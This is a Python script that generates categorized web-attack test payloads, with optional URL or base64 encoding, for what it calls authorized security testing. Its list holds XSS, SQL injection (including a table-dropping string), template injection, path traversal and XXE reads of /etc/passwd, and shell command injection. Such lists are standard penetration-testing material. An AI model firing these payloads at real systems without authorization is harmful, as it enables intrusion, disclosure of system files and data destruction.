#!/usr/bin/env python3
"""
Burp Payload Generator (standalone)
Generates and organizes categorized payloads for authorized web app security testing.
"""
import argparse
import json
import base64
import urllib.parse
from rich.console import Console
from rich.table import Table

console = Console()

PAYLOADS = {
    "xss": [
        "<script>alert(1)</script>",
        "\"><img src=x onerror=alert(1)>",
        "<svg/onload=alert(1)>",
    ],
    "sqli": [
        "' OR '1'='1",
        "' UNION SELECT NULL,NULL--",
        "'; DROP TABLE users--",
    ],
    "ssti": [
        "{{7*7}}",
        "${7*7}",
        "#{7*7}",
    ],
    "path_traversal": [
        "../../../../etc/passwd",
        "..\\..\\..\\..\\windows\\win.ini",
    ],
    "command_injection": [
        "; whoami",
        "| id",
        "$(whoami)",
    ],
    "xxe": [
        '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>',
    ],
}

def encode_payload(payload, encoding):
    if encoding == "url":
        return urllib.parse.quote(payload)
    if encoding == "base64":
        return base64.b64encode(payload.encode()).decode()
    if encoding == "double-url":
        return urllib.parse.quote(urllib.parse.quote(payload))
    return payload

def main():
    parser = argparse.ArgumentParser(description="Burp-style Payload Generator")
    parser.add_argument("-c", "--category", choices=list(PAYLOADS.keys()) + ["all"], default="all")
    parser.add_argument("-e", "--encoding", choices=["none", "url", "base64", "double-url"], default="none")
    parser.add_argument("-o", "--output", help="Save payloads to file (one per line)")
    args = parser.parse_args()

    categories = PAYLOADS.keys() if args.category == "all" else [args.category]

    table = Table(title="Generated Payloads")
    table.add_column("Category")
    table.add_column("Payload")

    all_payloads = []
    for cat in categories:
        for p in PAYLOADS[cat]:
            encoded = encode_payload(p, args.encoding) if args.encoding != "none" else p
            table.add_row(cat, encoded)
            all_payloads.append({"category": cat, "payload": encoded})

    console.print(table)

    if args.output:
        with open(args.output, "w") as f:
            for item in all_payloads:
                f.write(item["payload"] + "\n")
        console.print(f"[green]Saved {len(all_payloads)} payloads to {args.output}[/green]")

if __name__ == "__main__":
    main()